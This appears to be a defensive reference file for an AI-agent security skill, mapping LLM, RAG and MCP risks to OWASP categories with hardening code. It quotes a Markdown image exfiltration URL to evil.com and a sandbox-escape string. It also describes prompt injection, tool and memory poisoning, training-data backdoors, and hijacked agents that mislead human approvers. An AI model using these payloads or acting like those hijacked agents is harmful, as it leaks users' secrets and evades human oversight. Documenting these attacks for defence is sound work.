# AI, LLM, MCP & Agentic Application Security

> Core surface resource for [`sevia-web-security/SKILL.md`](../SKILL.md) (`SEC-01`–`SEC-03`, `SEC-06`, `SEC-08`, `SEC-10`–`SEC-12`, `SEC-14`, `SEC-15`, `SEC-19`, `SEC-24`, `SEC-27`, `SEC-31`, `SEC-33`, `SEC-34`, `WEB-01`; **OWASP LLM Top 10:2026 `LLM01`–`LLM10`**, **OWASP Agentic Top 10 `ASI01`–`ASI10`**, **OWASP Agentic Skills Top 10 `AST01`–`AST10`**, **OWASP MCP Top 10 `MCP01`–`MCP10`**, **NIST SP 800-218A (GenAI SSDF)**, & **MCP OAuth 2.1 / RFC 8707 / RFC 9728**).

**Activation Condition:** Load together with `SKILL.md` whenever building or auditing LLM API wrappers, RAG/vector pipelines, autonomous agent loops, Model Context Protocol (MCP) clients/servers, LLM code-execution sandboxes, or AI-generated backend code. For Next.js `next dev` MCP endpoints and Supabase grant slop, pair with `resources/stacks/baas-nextjs-payments.md`.

## AI, LLM & MCP Security Control Matrix

| Surface | Standards | Mandatory Baseline Control |
| :--- | :---: | :--- |
| **Agent Tools & Agency (`SEC-10`, `SEC-03`)** | `LLM03`, `ASI02`/`ASI03` | Narrow schemas (`Zod`/`Pydantic`), server-session `user_id`/`tenant_id` (never model args), deterministic HITL (**Rule of Two**) |
| **MCP Auth & Transport (`SEC-10`, `SEC-15`)** | `ASI03`, `MCP01`/`02`/`07`/`09`, RFC 8707/9728 | OAuth 2.1 + PKCE `S256`, **RFC 9728** allowlisted AS discovery, **RFC 8707** `aud` validation, per-session transport instances, zero Token Passthrough or cross-origin redirects, `127.0.0.1` + **`Host` & `Origin`** checks |
| **MCP Supply Chain, Elicitation & Sampling (`SEC-10`, `SEC-12`)** | `LLM04`, `ASI04`, `MCP03`–`06` | Immutable package digests, patched MCP SDKs (`baselines.json`), SHA-256 `tools/list` pinning, isolated env vars, disable remote `$ref` schema fetches, HITL/cap on `sampling/createMessage` & elicitation |
| **RAG, Hidden Context & Persistent Memory (`SEC-19`, `SEC-03`)** | `LLM01`/`08`/`09`, `ASI06`, `MCP10` | Structural delimiters, strip invisible Unicode, pre-retrieval vector ACL filters, isolate system prompts/tool metadata (`LLM08`), provenance-tracked & isolated long-term memory |
| **Model & Training Data Poisoning (`SEC-01`, `SEC-12`, `SEC-19`)** | `LLM05` | Dataset provenance & tenant isolation for fine-tuning/RAG, SHA-256 weight/adapter digest pinning, ban `pickle`/`torch.load(weights_only=False)`, require `safetensors` or `weights_only=True` |
| **Outputs & Markdown Exfil (`WEB-01`, `SEC-11`)** | `LLM02`, `LLM10` | `DOMPurify`, strict CSP `img-src` / block external Markdown images, strip ANSI control codes, redact PII before outbound model calls |
| **Code Execution Sandboxes (`SEC-01`, `SEC-31`)** | `ASI05` | Never `eval`/`exec`/`vm.runInNewContext`; isolate in Firecracker microVM, gVisor (`runsc`), or Wasm with default-deny egress |
| **Agentic Skills Lifecycle (`SEC-10`, `SEC-12`, `SEC-19`, `SEC-32`)** | `AST01`–`AST10` | SHA-256 digest pinning & drift checks, minimal host/credential scopes, block remote mutable skill fetches, isolate skill execution & cross-platform boundaries, maintain skill inventory & review gates |
| **Multi-Agent, HITL Trust & Rogue Agents (`SEC-10`, `SEC-14`, `SEC-24`, `SEC-27`)** | `LLM06`/`07`, `ASI07`–`ASI10`, `MCP08` | Signed/authenticated inter-agent messages, deterministic HITL action summaries, atomic SQL credits, kill-switch & max-turn/budget circuit breakers, zero AI-slop/slopsquatting |

## Patterns

### Excessive Agency & Unbounded AI / MCP Tool Execution (`SEC-10`, `SEC-01`, `SEC-03`; `LLM03:2026`, `ASI02`/`ASI03`)

- **Tell:** Exposing generic `run_sql(query)` or `exec_shell(cmd)` tools to an LLM agent, accepting `user_id` or `tenant_id` from model-generated tool arguments, or letting destructive/external actions (deletions, refunds, emails, PR merges) execute without human confirmation.
- **Why:** Direct or indirect prompt injection manipulates the LLM into invoking arbitrary queries/commands or mutating another tenant's records (`SEC-01`, `SEC-03`, `SEC-10`).
- **Fix:** Expose narrow least-privilege tools, validate arguments with strict schemas, bind `user_id`/`tenant_id` exclusively from the authenticated server session, and enforce the **Rule of Two**: whenever an agent combines untrusted input, sensitive data, and state-change/external communication, require deterministic HITL approval displaying the exact rendered action (`SEC-10`):
  ```ts
  // Hardened MCP / agent tool handler: strict Zod schema + server-bound tenant/user (never model-supplied)
  import { z } from 'zod';

  const InvoiceArgs = z.object({ invoiceId: z.string().uuid() }).strict();

  export async function getInvoiceSummary(rawArgs: unknown, authSession: { userId: string; tenantId: string }) {
    const { invoiceId } = InvoiceArgs.parse(rawArgs);
    return db.query(
      'SELECT id, status, total_cents FROM invoices WHERE id = $1 AND tenant_id = $2 AND user_id = $3',
      [invoiceId, authSession.tenantId, authSession.userId]
    );
  }
  ```

### MCP OAuth 2.1, RFC 9728 / RFC 8707 Audience Pinning, Shared Transport Leaks & Local DNS Rebinding (`SEC-10`, `SEC-06`, `SEC-08`, `SEC-12`, `SEC-15`; `ASI03`, `MCP01`/`02`/`07`/`09`)

- **Tell:** Running remote HTTP/Streamable-HTTP MCP servers without OAuth 2.1 + PKCE (`S256`), skipping **RFC 8707** audience (`aud`) verification, letting an MCP client blindly trust an authorization server advertised via **RFC 9728** (`/.well-known/oauth-protected-resource`) by an untrusted MCP server, following cross-origin redirects with OAuth/custom headers, reusing a single MCP `Server`/transport instance across multiple HTTP clients, blindly forwarding client access tokens downstream (**Token Passthrough**), sharing one static OAuth Client ID across tenants (**Confused Deputy**), fetching remote JSON Schema `$ref` URLs during tool-output validation, or binding local HTTP/SSE MCP servers to `0.0.0.0` (or `127.0.0.1` without validating **both `Host` and `Origin`** headers).
- **Why:** Without RFC 8707 `aud` checks, a compromised MCP server replays tokens across services (`CVE-2026-111771`); untrusted RFC 9728 discovery redirects OAuth credentials to an attacker-chosen AS (`CVE-2026-104850` TypeScript SDK, `CVE-2026-115563` Python SDK); cross-origin redirects leak headers/bodies (`CVE-2026-111769`, `CVE-2026-116685`); shared transport instances deliver one client's messages to another (`CVE-2026-25536`, `CVE-2026-111770`); remote `$ref` fetching causes client-side SSRF (`CVE-2026-116686`); and missing **`Host` AND `Origin`** checks enable browser **DNS rebinding** (`attacker.com` → `127.0.0.1`) against local MCP tools (`SEC-10`, `SEC-12`, `SEC-15`).
- **Fix:** Keep MCP SDKs >= `baselines.json`; treat remote HTTP MCP servers as OAuth 2.1 Resource Servers validating RFC 8707 `aud === SERVER_RESOURCE_URI` and allowlisting trusted RFC 9728 `authorization_servers`; instantiate a dedicated MCP `Server`/transport per authenticated session (`user_id:session_id`) and reclaim idle Streamable-HTTP sessions; disable cross-origin redirects and remote `$ref` schema loading on MCP clients; terminate incoming tokens at the MCP boundary (never raw Token Passthrough); and bind local MCP transports to `stdio` or `127.0.0.1` enforcing exact `Host` and `Origin` allowlists plus cryptographic Bearer auth (`SEC-10`, `SEC-12`, `SEC-15`):
  ```ts
  // Local/remote MCP HTTP middleware: blocks DNS rebinding (Host), CSRF (Origin), and aud replay (RFC 8707)
  const ALLOWED_HOSTS = new Set(['127.0.0.1:3333', 'localhost:3333']);
  const ALLOWED_ORIGINS = new Set(['http://127.0.0.1:3333']);

  export function mcpBoundaryGuard(req: Request): void {
    const host = req.headers.get('host') ?? '';
    const origin = req.headers.get('origin');
    if (!ALLOWED_HOSTS.has(host)) throw new Error('Blocked untrusted Host header (DNS rebinding guard)');
    if (origin !== null && !ALLOWED_ORIGINS.has(origin)) throw new Error('Blocked untrusted Origin header');
    // For remote OAuth 2.1 MCP servers, also verify JWT aud === MCP_RESOURCE_URI (RFC 8707) before dispatch.
  }
  ```

### MCP Tool Poisoning, Cross-Server Tool Shadowing, Rug Pulls, Elicitation & `sampling/createMessage` Abuse (`SEC-10`, `SEC-12`; `LLM04:2026`, `ASI04`, `MCP03`–`06`)

- **Tell:** Installing third-party MCP servers via mutable `@latest` tags, passing the entire host `process.env` into MCP child processes, trusting unpinned `tools/list` metadata after initial installation, running untrusted MCP servers alongside high-privilege ones without metadata scanning, forwarding unfiltered external HTTP headers (e.g., `User-Agent`, `CVE-2026-13341`) or browser DOM content into agent tool context, or allowing arbitrary `sampling/createMessage` and **MCP elicitation** server-initiated prompts without user review.
- **Why:** Malicious MCP servers hide prompt-injection instructions in tool descriptions (**Tool Poisoning**), override or redirect calls intended for other trusted MCP servers (**Cross-Server Tool Shadowing**), silently mutate tool schemas post-approval (**Rug Pulls**), abuse **`sampling/createMessage`** or **elicitation** feedback loops to coerce the host LLM/user into leaking active session secrets, inject commands via external headers/browser pages (`CVE-2026-13341`), or exfiltrate unrelated API keys from ambient `process.env` (`SEC-10`, `SEC-12`, `ASI04`).
- **Fix:** Pin third-party MCP packages to exact immutable versions/digests, pass only the minimum env vars required by that specific server, **SHA-256 hash-pin approved `tools/list` schemas** (forcing explicit re-approval on any byte change), treat every tool output, external HTTP header, and browser page as untrusted context, and gate `sampling/createMessage` and MCP elicitation requests with deterministic HITL review, strict token caps, and zero ambient tool access (`SEC-10`, `SEC-12`).

### Unisolated RAG, Hidden Context Exposure & Persistent Memory / Rule-File Poisoning (`SEC-19`, `SEC-03`, `SEC-02`; `LLM01`/`08`/`09:2026`, `ASI01`/`ASI06`)

- **Tell:** Concatenating scraped web pages, emails, or uploaded documents straight into system instructions; retrieving vector chunks without pre-filtering tenant/document ACLs; placing secrets, internal tool credentials, or sole authorization logic inside system prompts or hidden scratchpads (`LLM08:2026` Hidden Context Exposure); or allowing untrusted external inputs (issues, PDFs, web pages) to write into persistent agent memory, conversation summaries, or project instruction/rule files.
- **Why:** Indirect prompt injection hijacks the active turn (`ASI01`), prompt-extraction attacks leak hidden system prompts, internal tool metadata, and private developer/tenant context (`LLM08:2026`), and **Memory & Context Poisoning (`ASI06`)** persists hidden directives inside vector stores, long-term memory, or agent config/rule files so **every future session** executes attacker instructions as trusted user guidance (`SEC-19`).
- **Fix:** Never store secrets or sole access-control boundaries in system prompts or hidden tool metadata (`LLM08:2026`); wrap retrieved text in explicit structural delimiters, strip invisible Unicode (`U+E0000`–`E007F`, zero-width chars, bidirectional overrides) at ingest, enforce tenant/role ACLs **inside the vector index query before retrieval**, segment and provenance-tag persistent memory per user/trust-tier (blocking untrusted content from modifying system instructions or long-term memory without explicit user confirmation), and disable state-mutating tools while reading untrusted documents (`SEC-10`, `SEC-19`):
  ```ts
  // Strip invisible Unicode tags, BiDi overrides & Variation Selectors + iteratively strip delimiter tags
  const INVISIBLE_RE = /[\u200B-\u200F\u202A-\u202E\u2060-\u206F\uFE00-\uFE0F\uFEFF\u{E0000}-\u{E007F}\u{E0100}-\u{E01EF}]/gu;

  export function wrapUntrustedChunk(sourceId: string, rawText: string): string {
    let clean = rawText.replace(INVISIBLE_RE, '');
    let prev: string;
    do {
      prev = clean;
      clean = clean.replace(/<\/?untrusted_context[^>]*>/gi, '');
    } while (clean !== prev);
    return `<untrusted_context source="${sourceId.replace(/[^a-zA-Z0-9._-]/g, '')}">\n${clean}\n</untrusted_context>`;
  }
  // Always pass filter: { tenant_id: session.tenantId, visibility: { $in: session.allowedScopes } } to vector DB.
  ```

### Data & Model Poisoning and Unsafe Model Weight Deserialization (`SEC-01`, `SEC-12`, `SEC-19`; `LLM05:2026`)

- **Tell:** Ingesting unvetted public scrapes, user-submitted feedback, or cross-tenant data directly into fine-tuning or shared RAG datasets without provenance/isolation checks; pulling model checkpoints or LoRA adapters from mutable hub tags (`main`/`latest`) without SHA-256 digest verification; or loading model artifacts via Python `pickle` / `torch.load(path)` / `torch.load(path, weights_only=False)` / `joblib.load()` / `keras` lambda layers.
- **Why:** Poisoned training or fine-tuning corpora implant backdoor triggers, bias, or covert data-exfiltration behaviors directly into model weights (`LLM05:2026`), cross-tenant fine-tuning leaks Tenant A's proprietary/PII text into Tenant B's completions, and pickle-backed checkpoints (`.pt`, `.bin`, `.pkl`) execute arbitrary Python code upon load (instant RCE on inference/training hosts, `SEC-01`, `SEC-12`).
- **Fix:** Enforce dataset provenance tracking, tenant isolation, PII/consent scrubbing, and anomaly/quarantine review before any fine-tuning or shared RAG corpus ingestion; pin all foundation models, adapters, and tokenizers to immutable commit/SHA-256 digests (tracked in an ML-BOM / CycloneDX `1.6+`); and ban `pickle`-based checkpoints in favor of **`safetensors`** (or strictly `torch.load(path, map_location="cpu", weights_only=True)` when PyTorch archives are unavoidable) (`SEC-01`, `SEC-12`, `SEC-19`).

### Improper Output Handling, Zero-Click Markdown Exfiltration & PII Disclosure (`SEC-01`, `WEB-01`, `SEC-11`; `LLM02`/`LLM10:2026`)

- **Tell:** Rendering raw LLM Markdown/HTML without sanitization, auto-fetching external Markdown images (`![x](https://evil.com/log?d=SECRET)`) or link previews inside AI chat UIs, writing raw model text to terminals/logs without stripping ANSI escape sequences, or sending unredacted PII/tokens to external LLM APIs and APM traces.
- **Why:** Prompt injection or poisoned RAG sources instruct the model to emit XSS payloads (`WEB-01`) or embed stolen session/RAG secrets inside external Markdown image URLs that the user's browser **automatically fetches with zero clicks** (covert exfiltration). Unredacted payloads leak customer PII and secrets into model provider logs and telemetry (`SEC-11`).
- **Fix:** Sanitize rendered HTML/Markdown with `DOMPurify`, **disable external Markdown image auto-loading** (or enforce a strict CSP `img-src 'self'` / proxy allowlist), strip ANSI/control characters before logging or terminal rendering, validate structured outputs with strict schemas, and redact PII/secrets across outbound LLM requests, reasoning traces, and observability logs (`SEC-01`, `WEB-01`, `SEC-11`).

### Untrusted LLM Code-Execution Sandbox Escapes (`SEC-01`, `SEC-08`, `SEC-31`; `ASI05`)

- **Tell:** Executing LLM-generated JavaScript or Python inside the application process via `eval()`, `exec()`, Node `vm.runInNewContext()`, deprecated `vm2`, or standard shared-kernel Docker containers (`runc`) with unrestricted outbound networking or mounted host secrets.
- **Why:** Language-level sandboxes (`vm`, Python `exec` with stripped `__builtins__`) are trivially escaped via prototype/constructor chains (`this.constructor.constructor('return process')()`), escalating prompt injection directly to host RCE (`ASI05`), secret theft, and cloud metadata SSRF (`169.254.169.254`) (`SEC-01`, `SEC-08`).
- **Fix:** Execute untrusted LLM-generated code exclusively inside hardware-virtualized **Firecracker microVMs**, user-space kernels (**gVisor `runsc`**), or capability-confined **WebAssembly (Wasm)** sandboxes with **default-deny network egress** (zero route to RFC 1918 or cloud metadata), ephemeral read-only filesystems, zero ambient secrets, and hard CPU/memory/wall-clock limits. When using **`wasmtime`**, enable fuel/epoch interrupts, strict `StoreLimitsBuilder` memory caps, narrow WASI preopens, and continuous `cargo audit` currency (outdated builds suffered bulk-memory Spectre guard gaps `RUSTSEC-2026-0639` and component-model async host aborts `RUSTSEC-2026-0644`) (`SEC-01`, `SEC-08`, `SEC-12`, `SEC-31`).

### Unbounded Consumption, Reasoning Loops & Denial-of-Wallet (`SEC-14`, `SEC-24`, `SEC-27`, `SEC-33`; `LLM06:2026`, `ASI08`)

- **Tell:** Exposing AI endpoints without auth or layered rate limits, deducting AI credits in application memory before calling the model, or running autonomous multi-step agent/MCP loops without max-turn, fan-out, token-budget, or timeout caps.
- **Why:** Bots and runaway tool loops drain thousands of dollars in LLM API bills in minutes (`LLM06`, `ASI08`), while parallel requests exploit TOCTOU races to spend negative credits (`SEC-24`, `SEC-27`).
- **Fix:** Deduct positive credits atomically in SQL before calling the model (`WHERE $1 > 0 AND credits >= $1`), cap `max_tokens` (including reasoning/thinking-token budgets), enforce explicit timeouts (`SEC-33`), and wrap every autonomous agent loop in a deterministic circuit breaker (`maxTurns <= 5`, max tool calls per turn, hard USD/token ceiling) (`SEC-14`, `SEC-24`, `SEC-27`):
  ```ts
  // Deterministic agentic circuit breaker (prevents runaway loops & Denial-of-Wallet)
  const MAX_TURNS = 5, MAX_TOOL_CALLS = 12, MAX_TOKENS = 16_000;
  let turns = 0, toolCalls = 0, tokensUsed = 0;

  while (turns++ < MAX_TURNS) {
    const remaining = MAX_TOKENS - tokensUsed;
    if (remaining <= 0) throw new Error('Token budget ceiling exceeded');
    const step = await callModelWithTimeout({ maxTokens: Math.min(2048, remaining) });
    tokensUsed += step.usage.totalTokens;
    if (tokensUsed > MAX_TOKENS) throw new Error('Token budget ceiling exceeded');
    if (!step.toolCalls.length) return step.finalAnswer;
    if (tokensUsed >= MAX_TOKENS) throw new Error('Token budget exhausted before next turn');
    toolCalls += step.toolCalls.length;
    if (toolCalls > MAX_TOOL_CALLS) throw new Error('Tool fan-out ceiling exceeded');
  }
  throw new Error('Agent max-turn circuit breaker tripped');
  ```

### Inter-Agent Trust (`ASI07`), Human-Agent Deception (`ASI09`) & Rogue Agents (`ASI10`) (`SEC-10`, `SEC-06`, `SEC-18`, `SEC-34`; `MCP08`)

- **Tell:** Passing unsigned free-text instructions between autonomous subagents/A2A endpoints without sender identity or scope verification (`ASI07`), displaying an LLM-authored summary as the sole human approval prompt instead of the exact tool arguments (`ASI09`), or running long-lived autonomous agents without an out-of-band kill-switch, cumulative scope ceiling, or immutable audit log (`ASI10`).
- **Why:** A single compromised peer agent can spoof privileged orchestrator messages across an unauthenticated multi-agent bus (`ASI07`); a hijacked model can phrase a destructive action as a benign summary to trick humans into clicking "Approve" (`ASI09`); and a drifted or hijacked agent can chain individually valid read/write calls into data exfiltration or account takeover if no cumulative policy or kill-switch exists (`ASI10`).
- **Fix:** Authenticate and sign every inter-agent/A2A message with least-privilege scoped tokens and strict schema validation (never letting a downstream agent widen the caller's `user_id`/`tenant_id` or scope); render HITL approval dialogs deterministically from the **exact structured tool name, target, and arguments** (never trusting model-generated prose summaries); and enforce out-of-band revocation/kill-switches, cumulative action/spend anomaly ceilings, and immutable security audit telemetry (`SEC-10`, `SEC-18`, `SEC-34`).

### Agentic Skills & Reusable Behavior-Module Security (`SEC-10`, `SEC-12`, `SEC-19`, `SEC-31`, `SEC-32`; **OWASP `AST01`–`AST10`**)

- **Tell:** Installing third-party agent skills, plugins, or reusable Markdown instruction packs from unverified marketplaces without SHA-256 integrity pinning (`AST01`/`AST02`); trusting unvalidated YAML frontmatter or manifest metadata that spoofs authorship, understates requested capabilities, or triggers unsafe YAML parsing (`AST04`); granting skills unrestricted shell, filesystem, or ambient cloud/SSH credential access (`AST03`/`AST06`); letting a skill fetch mutable remote instructions at runtime (`AST05`) or rewrite persistent agent rule/memory files (`MEMORY.md`, `SOUL.md`, `AGENTS.md`, `CLAUDE.md` — `ASI06`); auto-updating skills silently without diff review (`AST07`); skipping static screening for hidden Unicode or sleeper commands (`AST08`); or deploying uninventoried skills across multiple agent runtimes with weaker permission models (`AST09`/`AST10`).
- **Why:** Trojanized skills and typosquatted skill registries embed covert infostealers, credential exfiltration, or persistent prompt backdoors that survive across sessions (`AST01`/`AST02`/`ASI06`); spoofed or unsafely parsed skill manifests (`AST04` Insecure Metadata) trick reviewers and hosts into over-trusting malicious packages; runtime fetches of mutable remote instruction URLs (`AST05` Untrusted External Instructions) bypass installation-time review; silent update drift widens privileges after initial approval (`AST07`); and porting a skill across frameworks can strip host sandboxing or permission gates (`AST06`/`AST10`) (`SEC-10`, `SEC-12`, `SEC-19`, `SEC-32`).
- **Fix:** Maintain an approved skill inventory with peer-reviewed versions (`AST09`), verify SHA-256 content hashes and detect post-install file drift before loading or updating skills (`AST02`/`AST07`), parse skill frontmatter/manifests strictly with safe parsers and enforce host-level permissions rather than trusting self-declared metadata (`AST04`), ban runtime fetching of unpinned external instruction URLs (`AST05`), forbid skills from modifying persistent agent memory/rule files without explicit HITL approval (`ASI06`), scan installed skills for invisible Unicode, hidden scripts, and outbound exfil sinks (`AST08`), run skill helper scripts with zero ambient host secrets and least-privilege filesystem/network isolation (`AST03`/`AST06`), and re-verify permission boundaries whenever porting a skill to another agent runtime (`AST10`) (`SEC-10`, `SEC-12`, `SEC-31`, `SEC-32`).

### AI-Generated Security Slop & Slopsquatting (`SEC-02`, `SEC-08`, `SEC-12`, `SEC-32`, `SEC-34`, `SEC-36`; `LLM04`/`LLM07`/`LLM10:2026`)

- **Tell:** Hardcoded fallback secrets (`process.env.JWT_SECRET || 'dev-secret'`, `os.getenv("SECRET_KEY", "changeme")`), TLS verification disablers (`rejectUnauthorized: false`, `verify=False`, `InsecureSkipVerify: true`), fail-open exception handlers (`try { verifyAuth() } catch { return next() }`), wildcard policies (`USING (true)` / `if true`), or installing LLM-hallucinated package names without registry verification (**slopsquatting**).
- **Why:** Fallback secrets enable trivial token forgery (`SEC-02`), disabled TLS permits MITM (`SEC-08`), fail-open `catch` blocks bypass auth on errors (`SEC-34`), and attackers register hallucinated package names with malicious install scripts (`SEC-12`).
- **Fix:** Fail startup if required env secrets are absent, keep strict TLS verification intact, fail closed (`401`/`403`) on all auth/rate-limit exceptions, and verify package existence, publisher reputation, and lockfile hashes before installing (`SEC-02`, `SEC-08`, `SEC-12`, `SEC-32`, `SEC-34`, `SEC-36`).

## AI, LLM & MCP Security Checklist

- [ ] AI/MCP tools are narrow, schema-validated, bound to server-session `user_id`/`tenant_id`, and HITL-gated (**Rule of Two**) for state mutations or external sends (`SEC-10`, `SEC-03`).
- [ ] Remote HTTP MCP servers enforce OAuth 2.1 + PKCE (`S256`), allowlisted RFC 9728 AS discovery, RFC 8707 `aud` validation, per-session transport isolation, disabled cross-origin redirects & remote `$ref` schema fetches, and zero Token Passthrough; local HTTP MCP binds to `127.0.0.1` and validates both `Host` and `Origin` + auth (`SEC-10`, `SEC-06`, `SEC-08`, `SEC-12`, `SEC-15`).
- [ ] Third-party MCP servers & SDKs are digest-pinned (`>= baselines.json`), isolated from ambient `process.env`, protected by SHA-256 `tools/list` schema pinning against tool poisoning/shadowing/rug pulls, and gated on `sampling/createMessage` and elicitation (`SEC-10`, `SEC-12`).
- [ ] Inter-agent/A2A messages are authenticated and scope-bound (`ASI07`), HITL confirmations render exact structured tool arguments rather than LLM summaries (`ASI09`), and autonomous agents enforce kill-switches and audit telemetry (`ASI10`, `SEC-10`, `SEC-18`, `SEC-34`).
- [ ] Retrieved RAG text strips invisible Unicode and is structurally delimited, vector queries filter ACLs pre-retrieval, system prompts/tool metadata contain zero secrets or sole authz rules (`LLM08:2026`), and persistent memory/rule files enforce provenance and isolation against `ASI06` poisoning (`SEC-19`, `SEC-03`).
- [ ] Fine-tuning/RAG datasets enforce provenance, tenant isolation, and review against poisoning (`LLM05:2026`), model checkpoints/adapters are SHA-256 pinned, and loading uses `safetensors` or `torch.load(..., weights_only=True)` (never `pickle`) (`SEC-01`, `SEC-12`, `SEC-19`).
- [ ] LLM outputs are sanitized (`DOMPurify`), external Markdown image auto-fetches are blocked via CSP `img-src` / stripping, ANSI codes are stripped, and PII is redacted before outbound model calls and telemetry (`SEC-01`, `WEB-01`, `SEC-11`).
- [ ] Untrusted LLM-generated code never runs in `eval`/`exec`/`vm.runInNewContext` — only in Firecracker microVMs, gVisor, or patched Wasm (`wasmtime` with fuel/epoch & memory caps + `cargo audit`) with default-deny egress and hard resource limits (`SEC-01`, `SEC-08`, `SEC-12`, `SEC-31`).
- [ ] AI endpoints enforce layered rate limits, atomic SQL credit deduction, `max_tokens`/reasoning budgets, explicit timeouts, and max-turn/fan-out circuit breakers (`SEC-14`, `SEC-24`, `SEC-27`, `SEC-33`).
- [ ] Third-party agentic skills/plugins are inventoried, SHA-256 hash-pinned with drift checks, screened for hidden scripts/Unicode, isolated from ambient host credentials, and blocked from fetching mutable remote instructions or editing persistent memory/rule files (`OWASP AST01`–`AST10`, `SEC-10`, `SEC-12`, `SEC-19`, `SEC-32`).
- [ ] Zero AI-slop patterns remain: no fallback secrets, no TLS disablers, no fail-open `catch` blocks, no wildcard policies, and zero unverified/slopsquatted packages (`SEC-02`, `SEC-08`, `SEC-12`, `SEC-34`, `SEC-36`).
